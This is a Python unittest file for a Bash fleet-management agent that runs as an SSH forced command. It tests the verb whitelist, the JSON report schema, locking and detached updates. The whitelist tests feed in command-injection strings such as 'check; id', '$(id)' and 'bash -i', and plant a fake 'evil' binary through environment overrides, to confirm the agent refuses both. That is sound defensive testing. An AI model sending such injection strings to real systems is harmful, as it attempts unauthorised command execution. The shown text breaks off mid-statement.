#!/usr/bin/env python3
"""fleet-agent (Unix): whitelist, JSON schema v1, lock, preflight, health, detach.

The agent is exercised for real (bash) inside a sandbox: every external tool it
touches (dnf, rpm, systemctl, docker, df, logger, sudo, systemd-run, pgrep,
nmcli, needs-restarting) is replaced by a stub placed first on PATH, and every
path (state, lock, /etc, power supply, reboot flag...) is redirected through
FLEET_AGENT_* variables. Nothing here needs root, a real host or the network.

"SSH killed during update" is simulated by running the verb in its own session
and killing that whole process group right after it answered: the detached job
must keep going and `report` must then return its final state.
"""

import json
import os
import re
import shutil
import signal
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
AGENT = ROOT / "dot_local/share/fleet/agent/fleet-agent.sh"
SYSUP = ROOT / "dot_local/bin/executable_sysup"
SUDOERS_TMPL = ROOT / ".chezmoiscripts/03-configure/run_always_install-sudoers-sysup.sh.tmpl"
INSTALL_TMPL = ROOT / ".chezmoiscripts/03-configure/run_after_install-fleet-agent.sh.tmpl"

V1_KEYS = {
    "schema", "host", "verb", "status", "reason", "packages", "changes",
    "health_before", "health_after", "preflight", "config_conflicts", "job",
    "reboot_required", "reboot_since", "os", "kernel", "major_available",
    "started", "ended", "log_tail",
}
AGENT_STATUSES = {
    "started", "running", "updated", "up-to-date", "degraded", "failed",
    "busy", "skipped", "unsupported",
}
VERBS = ["check", "update", "reboot-status", "reboot", "report", "packages"]

STUBS = {
    # Every stub records its invocation in $STUB_DIR/calls.log.
    "logger": 'echo "$*" >> "$STUB_DIR/logger.log"\n',
    "sudo": 'echo "sudo $*" >> "$STUB_DIR/sudo.log"\n',
    "pgrep": 'echo "pgrep $*" >> "$STUB_DIR/calls.log"\nexit "${STUB_PGREP_RC:-1}"\n',
    "nmcli": 'echo "nmcli $*" >> "$STUB_DIR/calls.log"\necho "${STUB_METERED:-no}"\n',
    "docker": (
        'echo "docker $*" >> "$STUB_DIR/calls.log"\n'
        '[ -f "$STUB_DIR/docker.out" ] && cat "$STUB_DIR/docker.out"\nexit 0\n'
    ),
    "needs-restarting": 'echo "needs-restarting $*" >> "$STUB_DIR/calls.log"\nexit "${STUB_NEEDS_RESTARTING_RC:-0}"\n',
    "rpm": 'echo "rpm $*" >> "$STUB_DIR/calls.log"\n[ -f "$STUB_DIR/rpm.db" ] && cat "$STUB_DIR/rpm.db"\nexit 0\n',
    "dnf": (
        'echo "dnf $*" >> "$STUB_DIR/calls.log"\n'
        'if [ "$2" = check-update ]; then\n'
        '  [ -n "${STUB_DNF_RC:-}" ] && { echo "dnf: error" >&2; exit "$STUB_DNF_RC"; }\n'
        '  i=0; while [ "$i" -lt "${STUB_DNF_PENDING:-0}" ]; do echo "pkg$i.x86_64 1.$i-1 updates"; i=$((i+1)); done\n'
        '  [ "${STUB_DNF_PENDING:-0}" -gt 0 ] && exit 100\nfi\nexit 0\n'
    ),
    "systemctl": (
        'echo "systemctl $*" >> "$STUB_DIR/calls.log"\n'
        'case "$1" in\n'
        '  --failed) [ -f "$STUB_DIR/failed.out" ] && cat "$STUB_DIR/failed.out"; exit 0 ;;\n'
        '  is-active) svc="$3"; [ -f "$STUB_DIR/down.list" ] && grep -qx "$svc" "$STUB_DIR/down.list" && exit 3; exit 0 ;;\n'
        'esac\nexit 0\n'
    ),
    "df": (
        'echo "df $*" >> "$STUB_DIR/calls.log"\n'
        'p="$2"\n'
        'echo "Filesystem 1024-blocks Used Available Capacity Mounted on"\n'
        'if [ "$p" = /boot ] && [ -n "${STUB_DF_BOOT_USE:-}" ]; then\n'
        '  echo "/dev/sda1 1000 1 1 ${STUB_DF_BOOT_USE}% /boot"\n'
        'elif [ "$p" = /boot ]; then\n'
        '  echo "/dev/sda2 1000 1 1 ${STUB_DF_ROOT_USE:-40}% /"\n'
        'else\n'
        '  echo "/dev/sda2 1000 1 1 ${STUB_DF_ROOT_USE:-40}% /"\nfi\n'
    ),
    "systemd-run": (
        'echo "$*" >> "$STUB_DIR/systemd-run.log"\n'
        'while [ "$#" -gt 0 ]; do\n'
        '  case "$1" in\n'
        '    --setenv=*) export "${1#--setenv=}" ;;\n'
        '    --) shift; break ;;\n'
        '  esac\n'
        '  shift\n'
        'done\n'
        '# Detached like a transient unit: own session, survives the caller.\n'
        'setsid "$@" >/dev/null 2>&1 </dev/null &\n'
    ),
}

SYSUP_STUB = r"""#!/usr/bin/env bash
echo "sysup $*" >> "$STUB_DIR/calls.log"
echo "started" > "$STUB_DIR/sysup.started"
echo "Updating things..."
[ -n "${STUB_SYSUP_OUTPUT:-}" ] && printf '%b\n' "$STUB_SYSUP_OUTPUT"
sleep "${STUB_SYSUP_SLEEP:-0}"
if [ -n "${STUB_RPM_AFTER:-}" ]; then printf '%b\n' "$STUB_RPM_AFTER" > "$STUB_DIR/rpm.db"; fi
if [ -n "${STUB_CREATE_FILES:-}" ]; then
  for f in $STUB_CREATE_FILES; do mkdir -p "$(dirname "$f")"; : > "$f"; done
fi
[ -n "${STUB_DOWN_AFTER:-}" ] && printf '%s\n' $STUB_DOWN_AFTER > "$STUB_DIR/down.list"
[ -n "${STUB_FAILED_AFTER:-}" ] && printf '%b\n' "$STUB_FAILED_AFTER" > "$STUB_DIR/failed.out"
echo "done" > "$STUB_DIR/sysup.finished"
exit "${STUB_SYSUP_RC:-0}"
"""

LINUX = sys.platform.startswith("linux")


class Sandbox:
    """Temp world for one test: stubs, state dir, fake /etc, fake sysfs."""

    def __init__(self):
        self.root = Path(tempfile.mkdtemp(prefix="fleet-agent-test-"))
        self.stub_dir = self.root / "stubs"
        self.bin = self.root / "bin"
        self.state = self.root / "state"
        self.etc = self.root / "etc"
        self.power = self.root / "power"
        self.modules = self.root / "modules"
        self.home = self.root / "home"
        for d in (self.stub_dir, self.bin, self.etc, self.power, self.modules, self.home):
            d.mkdir(parents=True)
        (self.modules / "6.1.0-1").mkdir()
        for name, body in STUBS.items():
            self._script(self.bin / name, "#!/usr/bin/env bash\n" + body)
        self._script(self.root / "sysup-stub", SYSUP_STUB)
        (self.root / "os-release").write_text('NAME="Debian GNU/Linux"\nVERSION_ID="12"\n')
        (self.stub_dir / "rpm.db").write_text("openssl 3.0.13-1\nbash 5.2-1\n")
        self.env = {
            **os.environ,
            "PATH": f"{self.bin}:{os.environ['PATH']}",
            "HOME": str(self.home),
            "STUB_DIR": str(self.stub_dir),
            "FLEET_AGENT_STATE_DIR": str(self.state),
            "FLEET_AGENT_SYSUP": str(self.root / "sysup-stub"),
            # no apt helper unless a test installs one (hermetic: never the real /usr/local/libexec)
            "FLEET_AGENT_APT_HELPER": str(self.root / "no-apt-helper"),
            "FLEET_AGENT_ETC_DIR": str(self.etc),
            "FLEET_AGENT_POWER_DIR": str(self.power),
            "FLEET_AGENT_MODULES_DIR": str(self.modules),
            "FLEET_AGENT_KERNEL": "6.1.0-1",
            "FLEET_AGENT_REBOOT_FLAG": str(self.root / "reboot-required"),
            "FLEET_AGENT_CRITICAL_FILE": str(self.root / "critical-services"),
            "FLEET_AGENT_OS_RELEASE": str(self.root / "os-release"),
            "FLEET_AGENT_HOST": "testhost",
            "FLEET_AGENT_PKGMGR": "dnf",
            "FLEET_AGENT_REBOOT_DELAY": "0",
            "SSH_CONNECTION": "100.64.0.9 50000 100.64.0.1 22",
            "FLEET_AGENT_TEST": "1",
        }
        self.env.pop("SSH_ORIGINAL_COMMAND", None)

    @staticmethod
    def _script(path, body):
        path.write_text(body)
        path.chmod(path.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)

    def cleanup(self):
        # Reap detached jobs before removing their files.
        for _ in range(100):
            if not (self.state / "update.lock").exists():
                break
            time.sleep(0.1)
        shutil.rmtree(self.root, ignore_errors=True)

    def run(self, command, extra_env=None, args=(), timeout=30):
        env = dict(self.env)
        env.update(extra_env or {})
        if command is None:
            env.pop("SSH_ORIGINAL_COMMAND", None)
        else:
            env["SSH_ORIGINAL_COMMAND"] = command
        return subprocess.run(
            ["bash", str(AGENT), *args], env=env, capture_output=True, text=True,
            timeout=timeout, stdin=subprocess.DEVNULL,
        )

    def json_of(self, proc):
        lines = proc.stdout.splitlines()
        assert len(lines) == 1, f"expected exactly one JSON line, got {proc.stdout!r} / {proc.stderr!r}"
        return json.loads(lines[0])

    def wait_final(self, extra_env=None, timeout=20):
        """Poll `report` until the job left started/running."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            proc = self.run("report", extra_env)
            data = self.json_of(proc)
            if data["status"] not in ("started", "running"):
                return proc, data
            time.sleep(0.2)
        raise AssertionError("update job never finished")

    def read(self, name):
        p = self.stub_dir / name
        return p.read_text() if p.exists() else ""


@unittest.skipUnless(LINUX, "agent behaviour tests stub Linux tooling")
class AgentCase(unittest.TestCase):
    def setUp(self):
        self.sb = Sandbox()
        self.addCleanup(self.sb.cleanup)


class Whitelist(AgentCase):
    def assert_refused(self, command, args=()):
        proc = self.sb.run(command, args=args)
        self.assertEqual(proc.returncode, 1, (command, proc.stdout, proc.stderr))
        self.assertEqual(proc.stdout, "", "a refusal must not print a result")
        self.assertIn("REFUSED", self.sb.read("logger.log"), "refusal must be logged")
        # Nothing was executed: no package tool, no sysup, no state created.
        calls = self.sb.read("calls.log")
        self.assertNotIn("sysup", calls)
        self.assertNotIn("dnf", calls)
        self.assertFalse((self.sb.stub_dir / "sysup.started").exists())
        self.assertFalse((self.sb.state / "jobs").exists())
        self.assertFalse((self.sb.state / "update.lock").exists())

    def test_unknown_verb(self):
        self.assert_refused("shutdown")

    def test_ping_is_not_an_agent_verb(self):
        self.assert_refused("ping")

    def test_extra_argument(self):
        self.assert_refused("check --all")

    def test_extra_argument_after_update(self):
        self.assert_refused("update foo")

    def test_shell_metacharacters(self):
        for cmd in ("check; id", "check && id", "check\nid", "$(id)", "check ", " check", "CHECK", "bash -i"):
            with self.subTest(cmd=cmd):
                self.assert_refused(cmd)

    def test_interactive_shell_attempt_has_no_command(self):
        # sshd leaves SSH_ORIGINAL_COMMAND unset for an interactive login.
        self.assert_refused(None)
        self.assert_refused("")

    def test_argv_is_refused_even_with_valid_verb(self):
        self.assert_refused("check", args=("--force",))

    def test_internal_job_entry_not_reachable_from_ssh_command(self):
        # The job runner is selected by environment, never by the command text.
        self.assert_refused("run-job")

    def test_job_entry_refused_when_reached_through_ssh(self):
        # FLEET_AGENT_JOB_ID selects the internal runner; with an SSH context
        # (SSH_CONNECTION / SSH_ORIGINAL_COMMAND) it must be refused, even with
        # the test flag, and run nothing.
        job = "20260101T000000Z-1"
        (self.sb.state / "jobs" / job).mkdir(parents=True)
        for cmd in (None, "check"):
            with self.subTest(cmd=cmd):
                proc = self.sb.run(cmd, {"FLEET_AGENT_JOB_ID": job})
                self.assertEqual(proc.returncode, 1, (proc.stdout, proc.stderr))
                self.assertEqual(proc.stdout, "")
                self.assertFalse((self.sb.stub_dir / "sysup.started").exists())

    def test_overrides_ignored_in_production_forced_command_path(self):
        # No FLEET_AGENT_TEST: sshd context. FLEET_AGENT_SYSUP / STATE_DIR etc.
        # must be ignored so an inherited variable can never swap the binary.
        evil = self.sb.root / "evil-sysup"
        marker = self.sb.root / "evil.ran"
        Sandbox._script(evil, f"#!/usr/bin/env bash\ntouch {marker}\n")
        evil_state = self.sb.root / "evil-state"
        env = {"FLEET_AGENT_TEST": "", "FLEET_AGENT_SYSUP": str(evil),
               "FLEET_AGENT_STATE_DIR": str(evil_state),
               "FLEET_AGENT_LOCK_DIR": str(self.sb.root / "evil-lock")}
        proc = self.sb.run("update", env)
        self.assertIn(proc.returncode, (0, 2, 3), proc.stderr)
        real_state = self.sb.home / ".local/state/fleet-agent"
        for _ in range(100):
            if not (real_state / "update.lock").exists():
                break
            time.sleep(0.1)
        self.assertFalse(marker.exists(), "overridden SYSUP binary was executed")
        self.assertFalse(evil_state.exists(), "overridden state dir was honoured")
        self.assertFalse((self.sb.root / "evil-lock").exists())
        self.assertTrue(real_state.exists(), "default state dir is used instead")

    def test_overrides_still_honoured_with_test_flag(self):
        proc = self.sb.run("update", {"FLEET_AGENT_TEST": "1"})
        self.assertEqual(self.sb.json_of(proc)["status"], "started")
        self.sb.wait_final()
        self.assertTrue((self.sb.stub_dir / "sysup.started").exists())

    def test_every_verb_is_accepted(self):
        for verb in ("check", "reboot-status", "report"):
            proc = self.sb.run(verb)
            self.assertIn(proc.returncode, (0, 2), (verb, proc.stderr))
        self.assertIn("call verb=check", self.sb.read("logger.log"))

    def test_log_file_override_receives_calls_and_refusals(self):
        log = self.sb.root / "agent.log"
        self.sb.run("reboot-status", {"FLEET_AGENT_LOG_FILE": str(log)})
        self.sb.run("nope", {"FLEET_AGENT_LOG_FILE": str(log)})
        text = log.read_text()
        self.assertIn("call verb=reboot-status", text)
        self.assertIn("REFUSED", text)
        self.assertIn("client=100.64.0.9", text)

    def test_refusal_log_neutralises_control_characters(self):
        self.sb.run("evil\x1b[31m\x07text")
        self.assertNotIn("\x1b", self.sb.read("logger.log"))
        self.assertNotIn("\x07", self.sb.read("logger.log"))


class PackagesVerb(AgentCase):
    """`packages`: read-only wrapper around `package-plan report --json`."""

    REPORT = {
        "schema": "package-report/1", "hostname": "testhost", "registered": True,
        "machine_profile": "base", "package_profile": "base", "legacy": False,
        "target_kind": "chezmoi-linux", "os": "linux", "source_branch": None,
        "source_commit": None, "managers": {}, "errors": [],
    }

    def fake_plan(self, body):
        d = self.sb.home / ".local" / "bin"
        d.mkdir(parents=True, exist_ok=True)
        plan = d / "package-plan"
        plan.write_text("#!/usr/bin/env bash\n" + body)
        plan.chmod(0o755)
        return plan

    def good_plan(self):
        args = self.sb.stub_dir / "plan.args"
        self.fake_plan(
            'echo "$*" > "$STUB_DIR/plan.args"\n'
            'echo "stdin=$(cat | wc -c)" >> "$STUB_DIR/plan.args"\n'
            "cat <<'JSON'\n" + json.dumps(self.REPORT, indent=2) + "\nJSON\n"
        )
        return args

    def test_accepted_and_arguments_are_exactly_report_json(self):
        args = self.good_plan()
        proc = self.sb.run("packages")
        self.assertEqual(proc.returncode, 0, proc.stderr)
        data = self.sb.json_of(proc)
        self.assertEqual(data["verb"], "packages")
        self.assertEqual(data["status"], "reported")
        self.assertIsNone(data["reason"])
        self.assertEqual(data["package_report"], self.REPORT)
        self.assertEqual(data["host"], "testhost")
        self.assertEqual(args.read_text().splitlines(), ["report --json", "stdin=0"])
        self.assertEqual(self.sb.read("sudo.log"), "")

    def test_leaves_update_lock_and_jobs_alone(self):
        self.good_plan()
        self.sb.run("packages")
        self.assertFalse((self.sb.state / "jobs").exists())
        self.assertFalse((self.sb.state / "update.lock").exists())

    def test_refused_forms_execute_nothing(self):
        args = self.good_plan()
        for cmd in ("packages extra", "packages;id", "PACKAGES", "packages ", " packages"):
            with self.subTest(cmd=cmd):
                proc = self.sb.run(cmd)
                self.assertEqual(proc.returncode, 1)
                self.assertEqual(proc.stdout, "")
                self.assertFalse(args.exists())
        proc = self.sb.run("packages", args=("--force",))
        self.assertEqual(proc.returncode, 1)
        self.assertFalse(args.exists())

    def test_missing_binary_is_unsupported(self):
        proc = self.sb.run("packages")
        self.assertEqual(proc.returncode, 0)
        data = self.sb.json_of(proc)
        self.assertEqual((data["status"], data["reason"]), ("unsupported", "package-plan-missing"))
        self.assertIsNone(data["package_report"])

    def test_non_executable_binary_is_unsupported(self):
        plan = self.fake_plan("echo '{}'\n")
        plan.chmod(0o644)
        data = self.sb.json_of(self.sb.run("packages"))
        self.assertEqual(data["reason"], "package-plan-missing")

    def test_nonzero_exit_is_report_error(self):
        self.fake_plan("echo '{\"schema\":\"package-report/1\"}'\nexit 3\n")
        proc = self.sb.run("packages")
        self.assertEqual(proc.returncode, 2)
        data = self.sb.json_of(proc)
        self.assertEqual((data["status"], data["reason"]), ("failed", "report-error"))
        self.assertIsNone(data["package_report"])

    def test_invalid_outputs_are_report_invalid(self):
        for body in ("echo 'not json'", "echo '[1,2]'", "echo '{\"schema\":\"other/1\"}'", "echo '\"x\"'", ":"):
            with self.subTest(body=body):
                self.fake_plan(body + "\n")
                proc = self.sb.run("packages")
                self.assertEqual(proc.returncode, 2)
                data = self.sb.json_of(proc)
                self.assertEqual((data["status"], data["reason"]), ("failed", "report-invalid"))

    def test_python3_absent_is_report_invalid(self):
        self.good_plan()
        slim = self.sb.root / "slim"
        slim.mkdir()
        for tool in ("bash", "env", "date", "tr", "sed", "awk", "cut", "head", "wc", "mktemp",
                     "rm", "rmdir", "cat", "uname", "hostname", "dirname", "basename", "timeout"):
            found = shutil.which(tool)
            if found:
                (slim / tool).symlink_to(found)
        proc = self.sb.run("packages", {"PATH": str(slim)})
        # The agent appends system dirs to PATH; skip when python3 still resolves there.
        if shutil.which("python3", path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"):
            self.skipTest("python3 present in the system dirs the agent appends to PATH")
        self.assertEqual(proc.returncode, 2, proc.stderr)
        self.assertEqual(self.sb.json_of(proc)["reason"], "report-invalid")

    def test_too_large_output(self):
        self.fake_plan("head -c 70000 /dev/zero | tr '\\0' 'a'\n")
        proc = self.sb.run("packages")
        self.assertEqual(proc.returncode, 2)
        self.assertEqual(self.sb.json_of(proc)["reason"], "report-too-large")

    def test_timeout_reason(self):
        self.fake_plan("exit 124\n")
        proc = self.sb.run("packages")
        self.assertEqual(proc.returncode, 2)
        self.assertEqual(self.sb.json_of(proc)["reason"], "report-timeout")

    def test_inherited_override_ignored_without_test_flag(self):
        marker = self.sb.root / "evil-ran"
        evil = self.sb.root / "evil"
        evil.write_text("#!/usr/bin/env bash\ntouch %s\necho '{}'\n" % marker)
        evil.chmod(0o755)
        env = {"FLEET_AGENT_PACKAGE_PLAN": str(evil), "FLEET_AGENT_TEST": ""}
        proc = self.sb.run("packages", env)
        self.assertFalse(marker.exists())
        self.assertEqual(self.sb.json_of(proc)["reason"], "package-plan-missing")

    def test_mktemp_failure_is_report_error_one_line(self):
        self.good_plan()
        proc = self.sb.run("packages", {"TMPDIR": str(self.sb.root / "no-such-dir")})
        self.assertEqual(proc.returncode, 2)
        data = self.sb.json_of(proc)
        self.assertEqual((data["status"], data["reason"]), ("failed", "report-error"))

    def test_temp_dir_removed_on_success_and_failure(self):
        tmp = self.sb.root / "tmpdir"
        tmp.mkdir()
        self.good_plan()
        self.sb.run("packages", {"TMPDIR": str(tmp)})
        self.assertEqual(list(tmp.iterdir()), [])
        self.fake_plan("exit 3\n")
        self.sb.run("packages", {"TMPDIR": str(tmp)})
        self.assertEqual(list(tmp.iterdir()), [])

    def test_temp_dir_removed_when_agent_is_terminated(self):
        tmp = self.sb.root / "tmpdir"
        tmp.mkdir()
        started = self.sb.stub_dir / "plan.started"
        self.fake_plan('touch "$STUB_DIR/plan.started"\nsleep 3\n')
        env = dict(self.sb.env, SSH_ORIGINAL_COMMAND="packages", TMPDIR=str(tmp))
        proc = subprocess.Popen(["bash", str(AGENT)], env=env, stdin=subprocess.DEVNULL,
                                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
                                start_new_session=True)
        try:
            deadline = time.time() + 10
            while not started.exists() and time.time() < deadline:
                time.sleep(0.05)
            self.assertTrue(started.exists())
            self.assertEqual(len(list(tmp.iterdir())), 1)
            proc.terminate()
            proc.communicate(timeout=20)
        finally:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except OSError:
                pass
        deadline = time.time() + 5
        while list(tmp.iterdir()) and time.time() < deadline:
            time.sleep(0.05)
        self.assertEqual(list(tmp.iterdir()), [])

    def test_agent_source_has_no_eval_and_only_report_json_calls(self):
        code = "\n".join(
            ln for ln in AGENT.read_text().splitlines() if not ln.lstrip().startswith("#")
        )
        self.assertNotRegex(code, r"\beval\b")
        self.assertEqual(len(re.findall(r'"\$bin" report --json', code)), 2)  # with / without timeout
        self.assertNotRegex(code, r"sudo[^\n]*package-plan")


class SchemaV1(AgentCase):
    def assert_v1(self, data, verb):
        self.assertEqual(set(data), V1_KEYS)
        self.assertEqual(data["schema"], 1)
        self.assertEqual(data["verb"], verb)
        self.assertIn(data["status"], AGENT_STATUSES)
        self.assertEqual(data["host"], "testhost")
        self.assertIsInstance(data["changes"], list)
        self.assertIsInstance(data["config_conflicts"], list)
        self.assertIsInstance(data["reboot_required"], bool)
        self.assertIn(data["preflight"].keys(), [{"ok", "blocked_by"}])
        for key in ("health_before", "health_after"):
            h = data[key]
            self.assertEqual(
                set(h), {"failed_units", "unhealthy_containers", "disk_free_pct", "critical_services_down"}
            )
        self.assertRegex(data["started"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")
        self.assertRegex(data["ended"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")
        self.assertLessEqual(len(data["log_tail"].splitlines()), 20)

    def test_check_up_to_date(self):
        proc = self.sb.run("check")
        data = self.sb.json_of(proc)
        self.assert_v1(data, "check")
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(data["status"], "up-to-date")
        self.assertEqual(data["packages"], 0)
        self.assertEqual(data["os"], "Debian GNU/Linux 12")
        self.assertEqual(data["kernel"], "6.1.0-1")
        self.assertEqual(data["health_before"]["disk_free_pct"]["/"], 60)

    def test_check_and_report_use_current_history_epoch(self):
        state_home = self.sb.root / "xdg-state"
        epoch = state_home / "chezmoi-autoupdate/history-epoch"
        epoch.parent.mkdir(parents=True)
        epoch.write_text("1\n")
        env = {"XDG_STATE_HOME": str(state_home)}
        self.assertNotIn("history_epoch", self.sb.json_of(self.sb.run("report", env)))
        helper = self.sb.home / ".local/bin/chezmoi_history_recovery.py"
        helper.parent.mkdir(parents=True)
        helper.touch()
        for verb in ("check", "report"):
            data = self.sb.json_of(self.sb.run(verb, env))
            self.assertEqual(data.pop("history_epoch"), "1")
            self.assert_v1(data, verb)
        job = "20261211T100000Z-1"
        job_dir = self.sb.state / "jobs" / job
        job_dir.mkdir(parents=True, exist_ok=True)
        (self.sb.state / "last-job").write_text(job + "\n")
        stored = self.sb.json_of(self.sb.run("check", env))
        stored.pop("history_epoch", None)
        stored["verb"] = "update"
        (job_dir / "state.json").write_text(json.dumps(stored, separators=(",", ":")) + "\n")
        epoch.write_text("2\n")
        data = self.sb.json_of(self.sb.run("report", env))
        self.assertEqual(data.pop("history_epoch"), "2")
        self.assert_v1(data, "report")
        epoch.write_text("unexpected\n")
        self.assertNotIn("history_epoch", self.sb.json_of(self.sb.run("report", env)))

    def test_check_reports_pending_without_updating(self):
        data = self.sb.json_of(self.sb.run("check", {"STUB_DNF_PENDING": "3"}))
        self.assert_v1(data, "check")
        self.assertEqual(data["packages"], 3)
        self.assertEqual(data["status"], "skipped")
        self.assertEqual(data["reason"], "updates_pending")
        self.assertFalse((self.sb.stub_dir / "sysup.started").exists(), "check must be read-only")

    def test_check_failure_is_not_up_to_date_dnf(self):
        proc = self.sb.run("check", {"STUB_DNF_RC": "1"})
        data = self.sb.json_of(proc)
        self.assert_v1(data, "check")
        self.assertEqual((data["status"], data["reason"], data["packages"]), ("failed", "check_failed", None))
        self.assertEqual(proc.returncode, 2)

    def test_check_failure_is_not_up_to_date_apt(self):
        self.sb._script(self.sb.bin / "apt-get", "#!/usr/bin/env bash\necho 'E: broken' >&2\nexit 100\n")
        data = self.sb.json_of(self.sb.run("check", {"FLEET_AGENT_PKGMGR": "apt"}))
        self.assertEqual((data["status"], data["reason"], data["packages"]), ("failed", "check_failed", None))

    def test_check_failure_is_not_up_to_date_pacman(self):
        self.sb._script(self.sb.bin / "checkupdates", "#!/usr/bin/env bash\necho 'cannot sync' >&2\nexit 1\n")
        data = self.sb.json_of(self.sb.run("check", {"FLEET_AGENT_PKGMGR": "pacman"}))
        self.assertEqual((data["status"], data["reason"], data["packages"]), ("failed", "check_failed", None))

    def test_check_healthy_apt_and_pacman_still_work(self):
        self.sb._script(self.sb.bin / "apt-get", "#!/usr/bin/env bash\necho 'Inst a [1] (2 x)'\necho 'Inst b [1] (2 x)'\nexit 0\n")
        data = self.sb.json_of(self.sb.run("check", {"FLEET_AGENT_PKGMGR": "apt"}))
        self.assertEqual((data["status"], data["packages"]), ("skipped", 2))
        self.sb._script(self.sb.bin / "checkupdates", "#!/usr/bin/env bash\nexit 2\n")  # 2 = no updates
        data = self.sb.json_of(self.sb.run("check", {"FLEET_AGENT_PKGMGR": "pacman"}))
        self.assertEqual((data["status"], data["packages"]), ("up-to-date", 0))

    def test_check_without_package_manager_is_unsupported(self):
        data = self.sb.json_of(self.sb.run("check", {"FLEET_AGENT_PKGMGR": "none"}))
        self.assert_v1(data, "check")
        self.assertEqual(data["status"], "unsupported")

    def test_reboot_status(self):
        data = self.sb.json_of(self.sb.run("reboot-status"))
        self.assert_v1(data, "reboot-status")
        self.assertFalse(data["reboot_required"])
        self.assertIsNone(data["reboot_since"])

    def test_report_without_job(self):
        proc = self.sb.run("report")
        data = self.sb.json_of(proc)
        self.assert_v1(data, "report")
        self.assertEqual((data["status"], data["reason"]), ("skipped", "no_job"))
        self.assertEqual(proc.returncode, 0)

    def test_update_started_then_report_final(self):
        proc = self.sb.run("update", {"STUB_SYSUP_SLEEP": "1"})
        started = self.sb.json_of(proc)
        self.assert_v1(started, "update")
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(started["status"], "started")
        self.assertRegex(started["job"], r"^\d{8}T\d{6}Z-\d+$")
        self.assertTrue(started["preflight"]["ok"])
        # update returned at once: sysup is still running (detached).
        running = self.sb.json_of(self.sb.run("report"))
        self.assert_v1(running, "report")
        self.assertIn(running["status"], ("started", "running"))
        self.assertEqual(running["job"], started["job"])

        proc, final = self.sb.wait_final({"STUB_RPM_AFTER": "openssl 3.0.15-1\nbash 5.2-1\nnewpkg 1.0-1"})
        # (STUB_RPM_AFTER only matters to the sysup stub inherited at launch; see below)
        self.assertIn(final["status"], ("updated", "up-to-date"))

    def test_update_final_state_lists_changes(self):
        env = {"STUB_RPM_AFTER": "openssl 3.0.15-1\nbash 5.2-1\nnewpkg 1.0-1"}
        started = self.sb.json_of(self.sb.run("update", env))
        self.assertEqual(started["status"], "started")
        proc, final = self.sb.wait_final()
        self.assert_v1(final, "report")
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(final["status"], "updated")
        self.assertEqual(final["job"], started["job"])
        self.assertEqual(final["packages"], 2)
        changes = {c["name"]: c for c in final["changes"]}
        self.assertEqual(changes["openssl"], {"name": "openssl", "from": "3.0.13-1", "to": "3.0.15-1"})
        self.assertEqual(changes["newpkg"], {"name": "newpkg", "from": None, "to": "1.0-1"})
        self.assertIn("Updating things...", final["log_tail"])
        self.assertEqual(self.sb.read("calls.log").count("sysup"), 1)
        self.assertNotIn("--reboot", self.sb.read("calls.log"))
        self.assertFalse((self.sb.state / "update.lock").exists(), "lock released at the end")

    def test_update_up_to_date_when_nothing_changed(self):
        self.sb.run("update")
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "up-to-date")
        self.assertEqual(final["packages"], 0)

    def test_update_detached_through_systemd_run_user_unit(self):
        started = self.sb.json_of(self.sb.run("update"))
        self.sb.wait_final()
        log = self.sb.read("systemd-run.log")
        self.assertIn("--user", log)
        self.assertIn(f"--unit=fleet-update-{started['job']}", log)

    def test_sysup_failure_is_failed_with_exit_2(self):
        self.sb.run("update", {"STUB_SYSUP_RC": "4"})
        proc, final = self.sb.wait_final()
        self.assertEqual(final["status"], "failed")
        self.assertEqual(final["reason"], "sysup_exit_4")
        self.assertEqual(proc.returncode, 2)

    def test_missing_sysup_is_failed(self):
        self.sb.run("update", {"FLEET_AGENT_SYSUP": str(self.sb.root / "nope")})
        _, final = self.sb.wait_final()
        self.assertEqual(final["status"], "failed")
        self.assertEqual(final["reason"], "sysup_exit_127")


class LockAndDetach(AgentCase):
    def test_concurrent_update_is_busy_exit_3(self):
        first = self.sb.json_of(self.sb.run("update", {"STUB_SYSUP_SLEEP": "3"}))
        self.assertEqual(first["status"], "started")
        proc = self.sb.run("update")
        data = self.sb.json_of(proc)
        self.assertEqual(proc.returncode, 3)
        self.assertEqual(data["status"], "busy")
        self.assertEqual(self.sb.read("calls.log").count("sysup"), 1, "second call must not run sysup")
        self.sb.wait_final()

    def test_reboot_is_busy_during_update_and_check_reports_running(self):
        self.sb.run("update", {"STUB_SYSUP_SLEEP": "3"})
        rb = self.sb.run("reboot")
        self.assertEqual(rb.returncode, 3)
        self.assertEqual(self.sb.json_of(rb)["status"], "busy")
        chk = self.sb.json_of(self.sb.run("check"))
        self.assertEqual(chk["status"], "running")
        self.assertEqual(self.sb.read("sudo.log"), "")
        self.sb.wait_final()

    def test_lock_is_atomic_across_simultaneous_calls(self):
        env = dict(self.sb.env, SSH_ORIGINAL_COMMAND="update", STUB_SYSUP_SLEEP="2")
        procs = [
            subprocess.Popen(["bash", str(AGENT)], env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            for _ in range(4)
        ]
        results = [p.communicate(timeout=30) + (p.returncode,) for p in procs]
        codes = sorted(r[2] for r in results)
        self.assertEqual(codes, [0, 3, 3, 3], results)
        self.sb.wait_final()
        self.assertEqual(self.sb.read("calls.log").count("sysup"), 1)

    def test_stale_lock_of_dead_process_is_taken_over(self):
        lock = self.sb.state / "update.lock"
        lock.mkdir(parents=True)
        (lock / "pid").write_text("999999\n")
        proc = self.sb.run("update")
        self.assertEqual(self.sb.json_of(proc)["status"], "started")
        self.sb.wait_final()

    def test_concurrent_stale_lock_takeover_has_a_single_winner(self):
        lock = self.sb.state / "update.lock"
        lock.mkdir(parents=True)
        (lock / "pid").write_text("999999\n")
        old = time.time() - 3600
        os.utime(lock, (old, old))
        env = dict(self.sb.env, SSH_ORIGINAL_COMMAND="update", STUB_SYSUP_SLEEP="2")
        procs = [
